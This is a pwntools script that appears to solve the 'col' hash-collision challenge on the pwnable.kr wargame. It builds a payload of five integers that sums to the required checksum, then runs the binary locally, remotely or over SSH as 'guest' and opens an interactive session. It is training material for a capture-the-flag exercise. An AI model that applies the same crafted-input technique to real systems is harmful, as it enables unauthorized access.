import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()

#context.terminal = ['tmux', 'splitw', '-v', '-p', '90']

pay = p32(0x21dd09ec - (0x01010101 * 4)) + b'\x01' * 16

PROG = ['./col', pay]
host, port = 'pwnable.kr', 2222

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(PROG, 'col', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d)


### ------------------ EXPLOIT ------------------ ###

r = start()

r.interactive()
